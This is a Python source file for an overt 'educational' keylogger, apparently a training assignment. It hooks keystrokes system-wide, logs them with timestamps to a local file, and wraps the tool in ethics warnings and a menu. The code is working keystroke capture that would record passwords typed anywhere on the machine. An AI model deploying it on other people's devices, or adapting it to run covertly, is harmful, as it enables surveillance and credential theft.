import keyboard
import datetime
import os
import time

class EthicalKeylogger:
    def __init__(self, log_file="keylog.txt"):
        self.log_file = log_file
        self.start_time = datetime.datetime.now()
        self.is_running = False
        
        # Create log file with warning header
        with open(self.log_file, 'w') as f:
            f.write("=" * 50 + "\n")
            f.write("EDUCATIONAL KEYLOGGER LOG\n")
            f.write("SkillCraft Technology - Task 04\n")
            f.write(f"Session started: {self.start_time}\n")
            f.write("=" * 50 + "\n\n")
    
    def log_keystroke(self, key):
        """Log each keystroke with timestamp"""
        timestamp = datetime.datetime.now().strftime("%H:%M:%S")
        
        try:
            # Handle special keys
            if key.name == 'space':
                key_pressed = ' '
            elif key.name == 'enter':
                key_pressed = '\n'
            elif key.name == 'tab':
                key_pressed = '\t'
            elif key.name == 'backspace':
                key_pressed = '[BACKSPACE]'
            elif key.name == 'delete':
                key_pressed = '[DELETE]'
            elif key.name == 'shift':
                key_pressed = '[SHIFT]'
            elif key.name == 'ctrl':
                key_pressed = '[CTRL]'
            elif key.name == 'alt':
                key_pressed = '[ALT]'
            elif len(key.name) == 1:
                key_pressed = key.name
            else:
                key_pressed = f'[{key.name.upper()}]'
            
            # Write to log file
            with open(self.log_file, 'a') as f:
                if key_pressed == '\n':
                    f.write(f" [{timestamp}]\n")
                else:
                    f.write(key_pressed)
            
            print(f"Key logged: {key_pressed}")
            
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def start_logging(self, duration=30):
        """Start keylogging for specified duration (seconds)"""
        print(f"🔴 KEYLOGGER STARTED")
        print(f"⏰ Will run for {duration} seconds")
        print(f"📁 Saving to: {self.log_file}")
        print(f"⚠️  REMINDER: Only use on your own computer!")
        print("Press ESC to stop early\n")
        
        self.is_running = True
        end_time = time.time() + duration
        
        # Set up keyboard listener
        keyboard.on_press(self.log_keystroke)
        
        try:
            while time.time() < end_time and self.is_running:
                # Check if ESC is pressed to stop
                if keyboard.is_pressed('esc'):
                    print("\n🛑 ESC pressed - Stopping keylogger...")
                    break
                time.sleep(0.1)
        
        except KeyboardInterrupt:
            print("\n🛑 Keylogger stopped by user")
        
        finally:
            keyboard.unhook_all()
            self.stop_logging()
    
    def stop_logging(self):
        """Stop keylogging and close log file"""
        self.is_running = False
        end_time = datetime.datetime.now()
        duration = end_time - self.start_time
        
        # Add session end info to log
        with open(self.log_file, 'a') as f:
            f.write(f"\n\n" + "=" * 50 + "\n")
            f.write(f"Session ended: {end_time}\n")
            f.write(f"Total duration: {duration}\n")
            f.write("=" * 50 + "\n")
        
        print(f"\n✅ KEYLOGGER STOPPED")
        print(f"📁 Log saved to: {self.log_file}")
        print(f"⏱️  Session duration: {duration}")
    
    def view_log(self):
        """Display the contents of the log file"""
        try:
            with open(self.log_file, 'r') as f:
                content = f.read()
                print("\n📋 KEYLOGGER LOG CONTENT:")
                print("-" * 30)
                print(content)
        except FileNotFoundError:
            print("❌ Log file not found!")
    
    def clear_log(self):
        """Clear the log file"""
        try:
            os.remove(self.log_file)
            print(f"🗑️  Log file {self.log_file} deleted!")
        except FileNotFoundError:
            print("❌ Log file not found!")

def show_warning():
    """Display ethical use warning"""
    print("⚠️" * 25)
    print("ETHICAL USE WARNING")
    print("⚠️" * 25)
    print("This keylogger is for EDUCATIONAL purposes only!")
    print("• Only use on YOUR OWN computer")
    print("• Get permission before using on others' devices")
    print("• Unauthorized keylogging is ILLEGAL")
    print("• Use responsibly for learning cybersecurity")
    print("⚠️" * 25)
    print()

def main():
    show_warning()
    
    keylogger = EthicalKeylogger()
    
    while True:
        print("\n🔐 EDUCATIONAL KEYLOGGER TOOL")
        print("SkillCraft Technology - Task 04")
        print("-" * 35)
        print("1. Start Keylogging (30 seconds)")
        print("2. Start Custom Duration")
        print("3. View Log File")
        print("4. Clear Log File")
        print("5. Show Warning")
        print("6. Exit")
        
        choice = input("\nEnter choice (1-6): ").strip()
        
        if choice == '1':
            keylogger.start_logging(30)
        
        elif choice == '2':
            try:
                duration = int(input("Enter duration in seconds: "))
                if duration > 0:
                    keylogger.start_logging(duration)
                else:
                    print("❌ Please enter a positive number!")
            except ValueError:
                print("❌ Please enter a valid number!")
        
        elif choice == '3':
            keylogger.view_log()
        
        elif choice == '4':
            confirm = input("Are you sure? (y/n): ").lower()
            if confirm == 'y':
                keylogger.clear_log()
        
        elif choice == '5':
            show_warning()
        
        elif choice == '6':
            print("\n👋 Thanks for using Educational Keylogger!")
            print("Remember: Use cybersecurity knowledge responsibly!")
            break
        
        else:
            print("❌ Invalid choice! Please select 1-6.")

if __name__ == "__main__":
    # Check if running with proper permissions
    print("Checking system permissions...")
    try:
        main()
    except Exception as e:
        print(f"❌ Error: {e}")
        print("💡 Try running as administrator/sudo if needed")
